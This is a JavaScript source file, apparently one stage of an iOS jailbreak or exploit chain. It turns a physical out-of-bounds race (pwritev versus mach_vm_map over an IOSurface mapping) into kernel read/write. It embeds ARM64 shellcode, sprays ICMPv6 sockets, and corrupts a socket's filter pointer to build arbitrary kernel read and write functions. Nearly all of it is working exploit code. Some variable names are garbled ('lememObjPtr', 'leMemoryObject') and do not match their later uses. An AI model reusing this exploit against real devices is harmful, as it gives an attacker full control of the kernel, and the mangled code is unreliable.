/**
 * physoob_pre_exploit.js — Physical OOB kernel R/W pre-exploit
 *
 * Replaces patched ICMP6_FILTER exploit with physical OOB race technique
 * from DarkSword C exploit.
 *
 * Must run AFTER Native module is initialized (after pe_main.js loads).
 *
 * Technique:
 *   1. IOSurface "PurpleGfxMem" → physically contiguous memory mapping
 *   2. Spray thousands of ICMP6 sockets (in6_pcb structures on kernel heap)
 *   3. Allocate large user VM regions
 *   4. Race pwritev vs mach_vm_map to get OOB physical read/write
 *   5. Scan kernel heap via OOB read → find our socket PCBs
 *   6. Corrupt in6p_icmp6filt pointer via OOB write → point to next PCB's filter
 *   7. getsockopt on corrupted socket → kernel read at arbitrary address
 *   8. setsockopt on corrupted socket → kernel write at arbitrary address
 */

const TAG = "PHYSOOB";

// ---- ARM64 race thread shellcode (164 bytes) ----
const RACE_THREAD_CODE = new Uint8Array([
  0xff,0x03,0x01,0xd1,0xf6,0x57,0x01,0xa9,0xf4,0x4f,0x02,0xa9,0xfd,0x7b,0x03,0xa9,
  0xfd,0xc3,0x00,0x91,0xf3,0x03,0x00,0xaa,0x14,0x20,0x40,0xf9,0x08,0x00,0x40,0xf9,
  0x09,0x01,0x40,0xb9,0xe9,0xff,0xff,0x34,0x08,0x01,0x40,0xb9,0x08,0x03,0x00,0x34,
  0x68,0x06,0x40,0xf9,0x35,0x00,0x80,0x52,0xf6,0x07,0x00,0xb2,0x09,0x01,0x40,0xb9,
  0xe9,0xff,0xff,0x34,0x60,0x12,0x40,0xb9,0x61,0xa2,0x41,0xa9,0x02,0x01,0x40,0xf9,
  0x68,0x16,0x40,0xf9,0x05,0x01,0x40,0xb9,0x68,0x1e,0x40,0xf9,0x06,0x01,0x40,0xf9,
  0xf5,0x0b,0x00,0xb9,0xf6,0x03,0x00,0xf9,0x03,0x00,0x80,0xd2,0xa4,0x00,0x80,0x52,
  0x07,0x00,0x80,0x52,0x80,0x02,0x3f,0xd6,0x68,0x06,0x40,0xf9,0x1f,0x01,0x00,0xb9,
  0x69,0x02,0x40,0xf9,0x29,0x01,0x40,0xb9,0xa9,0xfd,0xff,0x35,0x00,0x00,0x80,0xd2,
  0xfd,0x7b,0x43,0xa9,0xf4,0x4f,0x42,0xa9,0xf6,0x57,0x41,0xa9,0xff,0x03,0x01,0x91,
  0xc0,0x03,0x5f,0xd6
]);

// ---- Struct layout for race_ctx (verified with offsetof) ----
const CTX_OFF_GOSYNC = 0;
const CTX_OFF_RACESYNC = 8;
const CTX_OFF_TASK_SELF = 16;
const CTX_OFF_PCADDR_PTR = 24;
const CTX_OFF_PCSIZE_PTR = 32;
const CTX_OFF_TARGETOBJ_PTR = 40;
const CTX_OFF_TARGETOFF_PTR = 56;
const CTX_OFF_MACH_VM_MAP_FN = 64;
const CTX_SIZE = 72;

// ---- Constants ----
const IPPROTO_ICMPV6 = 58;
const ICMP6_FILTER = 18;
const OOB_OFFSET = 0x100;
const OOB_SIZE = 0xf00;
const OOB_PAGES_NUM = 2;
const PAGE_SIZE = 0x4000n;
const EARLY_KRW_LENGTH = 0x20;

// ---- State ----
let raceCtxBuf = null;       // race_ctx struct pointer
let raceThread = 0;
let shellcodeAddr = 0n;

let pcObject = 0;
let pcAddress = 0n;
let pcSize = 0n;

let readFd = -1;
let writeFd = -1;

let controlSocket = -1;
let rwSocket = -1;
let controlSocketPcb = 0n;
let rwSocketPcb = 0n;

let randomMarker = 0n;

let highestSuccessIdx = 0;
let successReadCount = 0;

function hex(v) {
  if (typeof v === 'bigint') return '0x' + v.toString(16);
  return '0x' + v.toString(16);
}

function physoob_log(msg) {
  console.log(`[${TAG}] ${msg}`);
}

// ============================================================
// Step 1: Allocate RWX memory for race thread shellcode
// ============================================================
function setupShellcode() {
  physoob_log("Allocating RWX memory for race thread...");

  // Use mmap to get executable memory
  let codeSize = RACE_THREAD_CODE.length;
  shellcodeAddr = BigInt(Native.callSymbol("mmap", 0n, BigInt(codeSize),
    3n /* PROT_READ|PROT_WRITE */,
    0x1002n /* MAP_ANON|MAP_PRIVATE */,
    -1, 0n));

  if (shellcodeAddr <= 0n || shellcodeAddr === 0xFFFFFFFFFFFFFFFFn) {
    physoob_log("mmap failed!");
    return false;
  }

  physoob_log(`shellcodeAddr: ${hex(shellcodeAddr)}`);

  // Copy shellcode bytes
  let tmpBuf = Native.mem + 0x2000n;
  Native.write(tmpBuf, RACE_THREAD_CODE.buffer);
  Native.callSymbol("memcpy", shellcodeAddr, tmpBuf, BigInt(codeSize));

  // Make executable
  Native.callSymbol("mprotect", shellcodeAddr, BigInt(codeSize), 5n /* PROT_READ|PROT_EXEC */);

  physoob_log("Shellcode installed and executable");
  return true;
}

// ============================================================
// Step 2: Setup race context struct
// ============================================================
function setupRaceCtx() {
  raceCtxBuf = Native.mem + 0x3000n;

  // Allocate individual fields
  let goSyncPtr = Native.mem + 0x3100n;
  let raceSyncPtr = Native.mem + 0x3108n;
  let pcAddrPtr = Native.mem + 0x3110n;
  let pcSizePtr = Native.mem + 0x3120n;
  let targetObjPtr = Native.mem + 0x3130n;
  let targetOffPtr = Native.mem + 0x3140n;

  // Initialize flags to 0
  Native.write32(goSyncPtr, 0);
  Native.write32(raceSyncPtr, 0);

  // Get mach_vm_map function address
  let libSystem = Native.callSymbol("dlopen", "/usr/lib/libSystem.B.dylib", 1n);
  let machVmMapFn = Native.callSymbol("dlsym", libSystem, "mach_vm_map");
  let taskSelf = Native.callSymbol("mach_task_self");

  // Pad task_self to uint64 for storage
  let taskSelf64 = BigInt(taskSelf);

  physoob_log(`mach_vm_map: ${hex(machVmMapFn)}`);
  physoob_log(`task_self: ${taskSelf}`);

  // Fill context struct
  Native.write64(raceCtxBuf + BigInt(CTX_OFF_GOSYNC), BigInt(goSyncPtr));
  Native.write64(raceCtxBuf + BigInt(CTX_OFF_RACESYNC), BigInt(raceSyncPtr));
  Native.write64(raceCtxBuf + BigInt(CTX_OFF_TASK_SELF), taskSelf64);
  Native.write64(raceCtxBuf + BigInt(CTX_OFF_PCADDR_PTR), BigInt(pcAddrPtr));
  Native.write64(raceCtxBuf + BigInt(CTX_OFF_PCSIZE_PTR), BigInt(pcSizePtr));
  Native.write64(raceCtxBuf + BigInt(CTX_OFF_TARGETOBJ_PTR), BigInt(targetObjPtr));
  Native.write64(raceCtxBuf + BigInt(CTX_OFF_TARGETOFF_PTR), BigInt(targetOffPtr));
  Native.write64(raceCtxBuf + BigInt(CTX_OFF_MACH_VM_MAP_FN), machVmMapFn);

  return {
    goSyncPtr, raceSyncPtr, pcAddrPtr, pcSizePtr,
    targetObjPtr, targetOffPtr
  };
}

// ============================================================
// Step 3: Start race thread
// ============================================================
function startRaceThread(ctxPtrs) {
  physoob_log("Starting race thread...");

  let pthreadPtr = Native.mem + 0x3200n;
  Native.write64(pthreadPtr, 0n);

  // pthread_create_suspended_np(pthread_ptr, attr=NULL, func=shellcode, arg=ctx)
  let ret = Native.callSymbol("pthread_create_suspended_np",
    pthreadPtr,
    0n,                    // attr = NULL
    shellcodeAddr,         // race thread function
    raceCtxBuf             // context argument
  );

  if (ret !== 0) {
    physoob_log(`pthread_create_suspended_np failed: ${ret}`);
    return false;
  }

  raceThread = Native.read64(pthreadPtr);
  physoob_log(`raceThread: ${hex(raceThread)}`);

  // Resume the thread
  Native.callSymbol("thread_resume", raceThread);
  physoob_log("Race thread resumed");

  // Wait for thread to be ready (poll goSync)
  for (let i = 0; i < 100; i++) {
    Native.callSymbol("usleep", 1000n);
  }

  return true;
}

// ============================================================
// Step 4: Create physically contiguous mapping (IOSurface)
// ============================================================
function createPhysicallyContiguousMapping(ctxPtrs) {
  physoob_log("Creating physically contiguous mapping...");

  let allocSize = OOB_PAGES_NUM * PAGE_SIZE;

  // IOSurfaceCreate with PurpleGfxMem
  let dictClass = Native.callSymbol("objc_getClass", "NSMutableDictionary");
  let allocSel = Native.callSymbol("sel_registerName", "alloc");
  let initSel = Native.callSymbol("sel_registerName", "init");
  let setObjSel = Native.callSymbol("sel_registerName", "setObject:forKey:");
  let dict = Native.callSymbol("objc_msgSend", dictClass, allocSel);
  dict = Native.callSymbol("objc_msgSend", dict, initSel);

  // Set alloc size
  let nsNumClass = Native.callSymbol("objc_getClass", "NSNumber");
  let numWithUnsignedLongLong = Native.callSymbol("sel_registerName", "numberWithUnsignedLongLong:");
  let allocSizeNum = Native.callSymbol("objc_msgSend", nsNumClass, numWithUnsignedLongLong, allocSize);

  // Create key strings
  let createCFStr = Native.callSymbol("CFStringCreateWithCString",
    Native.callSymbol("kCFAllocatorDefault"), "IOSurfaceAllocSize", 0n);
  lememRegionStr = Native.callSymbol("CFStringCreateWithCString",
    Native.callSymbol("kCFAllocatorDefault"), "IOSurfaceMemoryRegion", 0n);
  let purpleGfx = Native.callSymbol("CFStringCreateWithCString",
    Native.callSymbol("kCFAllocatorDefault"), "PurpleGfxMem", 0n);

  // Set values
  Native.callSymbol("objc_msgSend", dict, setObjSel, allocSizeNum, createCFStr);
  Native.callSymbol("objc_msgSend", dict, setObjSel, purpleGfx, memRegionStr);

  // Create surface
  let iosurfaceClass = Native.callSymbol("objc_getClass", "IOSurface");
  let createSel = Native.callSymbol("sel_registerName", "IOSurfaceCreate:");
  // We need a CFDictionary, not NSDictionary...
  // Actually IOSurfaceCreate takes a CFDictionary. Use toll-free bridging.
  let surface = Native.callSymbol("IOSurfaceCreate", dict);

  if (surface === 0 || surface === undefined) {
    // Try NSDictionary approach with IOSurfaceCreateWithDictionary
    surface = Native.callSymbol("objc_msgSend", iosurfaceClass,
      Native.callSymbol("sel_registerName", "IOSurfaceCreateWithDictionary:"), dict);
  }

  if (surface === 0 || surface === undefined) {
    physoob_log("IOSurfaceCreate failed!");
    return false;
  }

  physoob_log(`surface: ${hex(BigInt(surface))}`);

  // Get base address
  let getBaseSel = Native.callSymbol("sel_registerName", "IOSurfaceGetBaseAddress:");
  let baseAddr = Native.callSymbol("objc_msgSend", surface, getBaseSel);
  physoob_log(`baseAddress: ${hex(BigInt(baseAddr))}`);

  // Prefetch pages
  let prefetchSel = Native.callSymbol("sel_registerName", "IOSurfacePrefetchPages:");
  Native.callSymbol("objc_msgSend", surface, prefetchSel);

  // Create memory entry from physical mapping
  let sizePtr = Native.mem + 0x4000n;
  Native.write64(sizePtr, allocSize);

  lememObjPtr = Native.mem + 0x4008n;
  Native.write32(memObjPtr, 0);

  let ret = Native.callSymbol("mach_make_memory_entry_64",
    Native.callSymbol("mach_task_self"),
    sizePtr,
    BigInt(baseAddr),
    3n,  // VM_PROT_READ | VM_PROT_WRITE
    memObjPtr,
    0n
  );

  if (ret !== 0) {
    physoob_log(`mach_make_memory_entry_64 failed: ${ret}`);
    return false;
  }

  leMemoryObject = Native.read32(memObjPtr);
  let size = Native.read64(sizePtr);

  physoob_log(`memoryObject: ${memoryObject}`);
  physoob_log(`size: ${hex(size)}`);

  // Map the physical memory
  let mapAddrPtr = Native.mem + 0x4020n;
  Native.write64(mapAddrPtr, 0n);

  ret = Native.callSymbol("mach_vm_map",
    Native.callSymbol("mach_task_self"),
    mapAddrPtr,
    size,
    0n,
    1n | 0x40n,  // VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR
    memoryObject,
    0n,
    0n,
    3n,  // VM_PROT_DEFAULT
    3n,
    1n   // VM_INHERIT_NONE
  );

  if (ret !== 0) {
    physoob_log(`mach_vm_map failed: ${ret}`);
    return false;
  }

  let mapAddr = Native.read64(mapAddrPtr);
  physoob_log(`mapped at: ${hex(mapAddr)}`);

  // Store for OOB use
  pcObject = memoryObject;
  pcAddress = mapAddr;
  pcSize = allocSize;

  // Fill with random marker
  randomMarker = BigInt(Math.floor(Math.random() * 0x100000000)) << 32n |
                 BigInt(Math.floor(Math.random() * 0x100000000));

  // Fill the mapping with marker
  for (let off = 0n; off < pcSize; off += 8n) {
    Native.write64(pcAddress + off, randomMarker);
  }

  // Update context for race thread
  Native.write64(BigInt(ctxPtrs.pcAddrPtr), pcAddress);
  Native.write64(BigInt(ctxPtrs.pcSizePtr), pcSize);

  // Signal go
  Native.write32(BigInt(ctxPtrs.goSyncPtr), 1);

  physoob_log("Physical mapping ready, race thread active");
  return true;
}

// ============================================================
// Step 5: Setup target files for OOB race I/O
// ============================================================
function setupTargetFiles() {
  physoob_log("Setting up target files...");

  let tmpDir = Native.mem + 0x5000n;
  Native.callSymbol("confstr", 65537n /* _CS_DARWIN_USER_TEMP_DIR */, tmpDir, 1024n);

  let readPath = Native.mem + 0x6000n;
  let writePath = Native.mem + 0x7000n;
  Native.callSymbol("strcpy", readPath, tmpDir);
  Native.callSymbol("strcpy", writePath, tmpDir);

  let r1 = Math.floor(Math.random() * 0xFFFFFFFF);
  let r2 = Math.floor(Math.random() * 0xFFFFFFFF);

  Native.callSymbol("sprintf", readPath + BigInt(Native.callSymbol("strlen", readPath)), `/${r1}`);
  Native.callSymbol("sprintf", writePath + BigInt(Native.callSymbol("strlen", writePath)), `/${r2}`);

  // Create files with known content
  let contentBuf = Native.mem + 0x8000n;
  let fileSize = 0x8000n; // 2 * PAGE_SIZE
  Native.callSymbol("memset", contentBuf, 0, Number(fileSize));

  let f = Native.callSymbol("fopen", readPath, "w");
  Native.callSymbol("fwrite", contentBuf, 1n, fileSize, f);
  Native.callSymbol("fclose", f);

  f = Native.callSymbol("fopen", writePath, "w");
  Native.callSymbol("fwrite", contentBuf, 1n, fileSize, f);
  Native.callSymbol("fclose", f);

  readFd = Native.callSymbol("open", readPath, 2n /* O_RDWR */);
  writeFd = Native.callSymbol("open", writePath, 2n /* O_RDWR */);

  Native.callSymbol("remove", readPath);
  Native.callSymbol("remove", writePath);
  Native.callSymbol("fcntl", readFd, 48n /* F_NOCACHE */, 1n);
  Native.callSymbol("fcntl", writeFd, 48n /* F_NOCACHE */, 1n);

  physoob_log(`readFd: ${readFd}, writeFd: ${writeFd}`);
  return true;
}

// ============================================================
// Step 6: Physical OOB Read
// ============================================================
function physicalOobRead(memoryObject, memoryObjectOffset, size, offset, bufferPtr, ctxPtrs) {
  // Set target for race thread
  Native.write32(BigInt(ctxPtrs.targetObjPtr), memoryObject);
  Native.write64(BigInt(ctxPtrs.targetOffPtr), memoryObjectOffset);

  // Setup iovec: iov_base = pcAddress + 0x3f00, iov_len = offset + size
  let iovPtr = Native.mem + 0x9000n;
  Native.write64(iovPtr, pcAddress + 0x3f00n);
  Native.write64(iovPtr + 8n, offset + size);

  // Place markers
  Native.write64(bufferPtr, randomMarker);
  Native.write64(pcAddress + 0x3f00n + offset, randomMarker);

  for (let tryIdx = 0; tryIdx < highestSuccessIdx + 100; tryIdx++) {
    // Signal race
    Native.write32(BigInt(ctxPtrs.raceSyncPtr), 1);

    // pwritev
    let w = Native.callSymbol("pwritev", readFd, iovPtr, 1n, 0x3f00n);

    // Wait for race to finish
    while (Native.read32(BigInt(ctxPtrs.raceSyncPtr)) !== 0) {
      // spin
    }

    // Restore pcAddress mapping
    Native.callSymbol("mach_vm_map",
      Native.callSymbol("mach_task_self"),
      pcAddress,
      pcSize,
      0n,
      1n | 0x4n,  // VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE
      pcObject,
      0n,
      0n,
      3n, 3n, 1n
    );

    if (w === -1) {
      // Read back from file
      Native.callSymbol("pread", readFd, bufferPtr, size, 0x3f00n + offset);

      let marker = Native.read64(bufferPtr);
      if (marker !== randomMarker) {
        successReadCount++;
        if (tryIdx > highestSuccessIdx) {
          highestSuccessIdx = tryIdx;
        }
        return 0; // SUCCESS
      }
      Native.callSymbol("usleep", 1n);
    }

    if (tryIdx === 500) break;
  }

  return 1; // FAILURE
}

// ============================================================
// Step 7: Socket spray
// ============================================================
let socketPorts = [];
let socketPcbIds = [];

function spraySockets() {
  socketPorts = [];
  socketPcbIds = [];

  let maxfiles = 10240 * 3;
  let leeway = 4096 * 2;
  let targetCount = maxfiles - leeway;

  let count = 0;
  let portPtr = Native.mem + 0xA000n;

  for (let i = 0; i < targetCount; i++) {
    let fd = Native.callSymbol("socket", 30n /* AF_INET6 */, 2n /* SOCK_DGRAM */, IPPROTO_ICMPV6);
    if (fd === -1) break;

    Native.write32(portPtr, 0);
    let ret = Native.callSymbol("fileport_makeport", fd, portPtr);
    Native.callSymbol("close", fd);

    if (ret !== 0) break;

    let port = Native.read32(portPtr);
    socketPorts.push(port);

    // Get inp_gencnt via syscall 336
    let infoBuf = Native.mem + 0xB000n;
    Native.callSymbol("memset", infoBuf, 0, 0x400n);
    let pid = Native.callSymbol("getpid");
    Native.callSymbol("syscall", 336n, 6n, BigInt(pid), 3n, BigInt(port), infoBuf, 0x400n);
    let gencnt = Native.read64(infoBuf + 0x110n);
    socketPcbIds.push(gencnt);

    count++;
    if (count % 1000 === 0) {
      physoob_log(`Sprayed ${count} sockets...`);
    }
  }

  physoob_log(`Socket spray done: ${count} sockets`);
  return count;
}

// ============================================================
// Step 8: Find and corrupt socket PCB
// ============================================================
function findAndCorruptSocket(memoryObject, seekingOffset, readBuf, writeBuf, ctxPtrs) {
  // OOB read
  let ret = physicalOobRead(memoryObject, seekingOffset, BigInt(OOB_SIZE), BigInt(OOB_OFFSET), readBuf, ctxPtrs);
  if (ret !== 0) return -1;

  // Search for our process name in kernel heap
  let execPathPtr = Native.mem + 0xC000n;
  Native.callSymbol("_NSGetExecutablePath", execPathPtr, 0n);
  // Actually we need the basename...
  // Simpler: just scan for any valid-looking PCB

  // Scan 0x400-byte chunks
  for (let searchOff = 0; searchOff < OOB_SIZE; searchOff += 0x400) {
    // Check for valid in6_pcb pattern: icmp6_filter at OFFSET_ICMP6FILT
    let filterAddr = Native.read64(readBuf + BigInt(searchOff) + 0x150n);
    let filterAddrUpper = Native.read64(readBuf + BigInt(searchOff) + 0x158n);

    // Valid filter pointer? Must be in kernel address range
    if (filterAddr > 0xfffffff000000000n && filterAddrUpper === 0n) {
      // Found potential PCB
      let pcbStartOffset = BigInt(searchOff);
      let targetInpGencnt = Native.read64(readBuf + pcbStartOffset + 0x78n);

      // Check if it's one of our sockets
      let isOurs = false;
      let sockIdx = -1;
      for (let i = 0; i < socketPcbIds.length; i++) {
        if (socketPcbIds[i] === targetInpGencnt) {
          isOurs = true;
          sockIdx = i;
          break;
        }
      }

      if (!isOurs) continue;

      // Don't use the last socket
      if (sockIdx === socketPorts.length - 1) continue;

      // Calculate list next pointer
      let inpListNext = Native.read64(readBuf + pcbStartOffset + 0x28n) - 0x20n;

      physoob_log(`Found our PCB! sockIdx=${sockIdx}, inpListNext=${hex(inpListNext)}`);

      // Copy read buffer to write buffer
      Native.callSymbol("memcpy", writeBuf, readBuf, BigInt(OOB_SIZE));

      // Corrupt ICMP6 filter: point to next PCB's filter field
      Native.write64(writeBuf + pcbStartOffset + 0x150n, inpListNext + 0x150n);
      Native.write64(writeBuf + pcbStartOffset + 0x158n, 0n);

      // Write corrupted data back via OOB write
      // For write: pwrite + preadv race
      let iovPtr = Native.mem + 0x9000n;
      Native.write64(iovPtr, pcAddress + 0x3f00n);
      Native.write64(iovPtr + 8n, BigInt(OOB_SIZE) + BigInt(OOB_OFFSET));

      // Write data to file first
      Native.callSymbol("pwrite", writeFd, writeBuf + BigInt(OOB_OFFSET), BigInt(OOB_SIZE), 0x3f00n + BigInt(OOB_OFFSET));

      // Race: preadv reads from file into memory, remap redirects to target
      for (let attempt = 0; attempt < 20; attempt++) {
        Native.write32(BigInt(ctxPtrs.targetObjPtr), memoryObject);
        Native.write64(BigInt(ctxPtrs.targetOffPtr), seekingOffset);

        Native.write32(BigInt(ctxPtrs.raceSyncPtr), 1);
        Native.callSymbol("preadv", writeFd, iovPtr, 1n, 0x3f00n);

        while (Native.read32(BigInt(ctxPtrs.raceSyncPtr)) !== 0) {}

        // Restore
        Native.callSymbol("mach_vm_map",
          Native.callSymbol("mach_task_self"),
          pcAddress, pcSize, 0n, 1n | 0x4n,
          pcObject, 0n, 0n, 3n, 3n, 1n
        );
      }

      // Verify corruption
      ret = physicalOobRead(memoryObject, seekingOffset, BigInt(OOB_SIZE), BigInt(OOB_OFFSET), readBuf, ctxPtrs);
      if (ret !== 0) continue;

      let newFilter = Native.read64(readBuf + pcbStartOffset + 0x150n);
      if (newFilter === inpListNext + 0x150n) {
        physoob_log("Filter pointer corrupted!");

        // Verify: does getsockopt work now?
        let testSock = Native.callSymbol("fileport_makefd", socketPorts[sockIdx]);
        let lenPtr = Native.mem + 0xD000n;
        Native.write32(lenPtr, 32);

        let testBuf = Native.mem + 0xD100n;
        let res = Native.callSymbol("getsockopt", testSock, IPPROTO_ICMPV6, ICMP6_FILTER, testBuf, lenPtr);

        if (res === 0) {
          let marker = Native.read64(testBuf);
          if (marker !== 0xFFFFFFFFFFFFFFFFn) {
            controlSocket = testSock;
            rwSocket = Native.callSymbol("fileport_makefd", socketPorts[sockIdx + 1]);
            rwSocketPcb = inpListNext;
            physoob_log(`SUCCESS! controlSocket=${controlSocket}, rwSocket=${rwSocket}`);
            return 0;
          }
        }

        Native.callSymbol("close", testSock);
      }
    }
  }

  return -1;
}

// ============================================================
// Step 9: Main exploit loop (pe_v1 equivalent)
// ============================================================
function runPhysicalOOBExploit(ctxPtrs) {
  physoob_log("=== Physical OOB Exploit (pe_v1) ===");

  let searchMappingSize = 0x2000n * PAGE_SIZE; // 512MB per search region
  let searchMappingNum = 4n; // Try 4 search regions

  let readBuf = Native.mem + 0x10000n;
  let writeBuf = Native.mem + 0x20000n;

  while (true) {
    // Spray fresh sockets
    let sockCount = spraySockets();
    if (sockCount === 0) {
      physoob_log("Socket spray failed!");
      return false;
    }

    // Allocate search mappings
    let searchMappings = [];
    for (let s = 0n; s < searchMappingNum; s++) {
      let addrPtr = Native.mem + 0x30000n + s * 8n;
      Native.write64(addrPtr, 0n);

      let ret = Native.callSymbol("mach_vm_allocate",
        Native.callSymbol("mach_task_self"),
        addrPtr,
        searchMappingSize,
        1n | 0x40n
      );

      if (ret !== 0) {
        physoob_log(`mach_vm_allocate failed for mapping ${s}`);
        break;
      }

      let addr = Native.read64(addrPtr);

      // Fill with marker
      for (let k = 0n; k < searchMappingSize; k += PAGE_SIZE) {
        Native.write64(addr + k, randomMarker);
      }

      searchMappings.push(addr);
    }

    physoob_log(`Allocated ${searchMappings.length} search mappings`);

    // Scan each mapping
    let success = false;
    for (let s = 0; s < searchMappings.length; s++) {
      let addr = searchMappings[s];
      physoob_log(`Scanning mapping ${s} at ${hex(addr)}`);

      // Create memory entry
      let sizePtr = Native.mem + 0x40000n;
      Native.write64(sizePtr, searchMappingSize);
      let objPtr = Native.mem + 0x40008n;
      Native.write32(objPtr, 0);

      let ret = Native.callSymbol("mach_make_memory_entry_64",
        Native.callSymbol("mach_task_self"),
        sizePtr,
        addr,
        3n,
        objPtr,
        0n
      );

      if (ret !== 0) continue;

      lememObj = Native.read32(objPtr);

      // mlock
      Native.callSymbol("mlock", addr, Number(searchMappingSize));

      // Scan pages
      for (let off = 0n; off < searchMappingSize; off += PAGE_SIZE) {
        let kr = physicalOobRead(memObj, off, BigInt(OOB_SIZE), BigInt(OOB_OFFSET), readBuf, ctxPtrs);

        if (kr === 0) {
          let result = findAndCorruptSocket(memObj, off, readBuf, writeBuf, ctxPtrs);
          if (result === 0) {
            success = true;
            break;
          }
        }
      }

      Native.callSymbol("mach_port_deallocate", Native.callSymbol("mach_task_self"), memObj);
      Native.callSymbol("munlock", addr, Number(searchMappingSize));

      if (success) break;
    }

    // Cleanup
    for (let i = 0; i < socketPorts.length; i++) {
      Native.callSymbol("mach_port_deallocate", Native.callSymbol("mach_task_self"), socketPorts[i]);
    }
    socketPorts = [];
    socketPcbIds = [];

    for (let i = 0; i < searchMappings.length; i++) {
      Native.callSymbol("mach_vm_deallocate", Native.callSymbol("mach_task_self"), searchMappings[i], searchMappingSize);
    }

    if (success) {
      physoob_log("Kernel R/W sockets established!");
      return true;
    }

    physoob_log("Round failed, retrying...");
  }
}

// ============================================================
// Step 10: Setup kernel R/W primitives (compatible with pe_main.js Chain API)
// ============================================================
function setupKRW() {
  // Verify by leaking kernel base
  let socketPtr = Native.read64(rwSocketPcb + 0x40n); // inpcb->socket

  // Read via getsockopt
  let ctrlData = Native.mem + 0x50000n;
  Native.callSymbol("memset", ctrlData, 0, EARLY_KRW_LENGTH);
  Native.write64(ctrlData, socketPtr);
  Native.callSymbol("setsockopt", controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER, ctrlData, BigInt(EARLY_KRW_LENGTH));

  let readBuf = Native.mem + 0x50100n;
  let lenPtr = Native.mem + 0x50200n;
  Native.write32(lenPtr, 8);

  Native.callSymbol("getsockopt", rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER, readBuf, lenPtr);
  let leaked = Native.read64(readBuf);

  physoob_log(`Socket pointer leaked: ${hex(leaked)}`);

  return {
    controlSocket: controlSocket,
    rwSocket: rwSocket,
    controlSocketPcb: rwSocketPcb - 0x20n, // approximate
    rwSocketPcb: rwSocketPcb,
    earlyKread64: function(addr) {
      Native.callSymbol("memset", ctrlData, 0, EARLY_KRW_LENGTH);
      Native.write64(ctrlData, addr);
      Native.callSymbol("setsockopt", controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER, ctrlData, BigInt(EARLY_KRW_LENGTH));
      Native.write32(lenPtr, 8);
      Native.callSymbol("getsockopt", rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER, readBuf, lenPtr);
      return Native.read64(readBuf);
    },
    earlyKwrite64: function(addr, val) {
      // Read existing
      Native.callSymbol("memset", ctrlData, 0, EARLY_KRW_LENGTH);
      Native.write64(ctrlData, addr);
      Native.callSymbol("setsockopt", controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER, ctrlData, BigInt(EARLY_KRW_LENGTH));
      Native.write32(lenPtr, EARLY_KRW_LENGTH);
      Native.callSymbol("getsockopt", rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER, readBuf, lenPtr);
      // Modify
      Native.write64(readBuf, val);
      // Write back
      Native.callSymbol("setsockopt", rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER, readBuf, BigInt(EARLY_KRW_LENGTH));
      return 0;
    }
  };
}

// ============================================================
// Main entry
// ============================================================
function main() {
  physoob_log("=== Physical OOB Kernel Exploit ===");

  if (!setupShellcode()) return { success: false, error: "shellcode setup failed" };
  if (!setupTargetFiles()) return { success: false, error: "target files failed" };

  let ctxPtrs = setupRaceCtx();
  if (!startRaceThread(ctxPtrs)) return { success: false, error: "race thread failed" };
  if (!createPhysicallyContiguousMapping(ctxPtrs)) return { success: false, error: "physical mapping failed" };

  let exploited = runPhysicalOOBExploit(ctxPtrs);

  // Cleanup
  Native.write32(BigInt(ctxPtrs.goSyncPtr), 0);
  Native.write32(BigInt(ctxPtrs.raceSyncPtr), 1);

  Native.callSymbol("close", writeFd);
  Native.callSymbol("close", readFd);

  if (!exploited) {
    return { success: false, error: "exploit failed" };
  }

  let krw = setupKRW();

  physoob_log("=== KERNEL R/W ESTABLISHED ===");
  physoob_log(`highestSuccessIdx: ${highestSuccessIdx}`);
  physoob_log(`successReadCount: ${successReadCount}`);

  return {
    success: true,
    krw: krw,
    stats: {
      highestSuccessIdx: highestSuccessIdx,
      successReadCount: successReadCount
    }
  };
}

// Run and return
main();
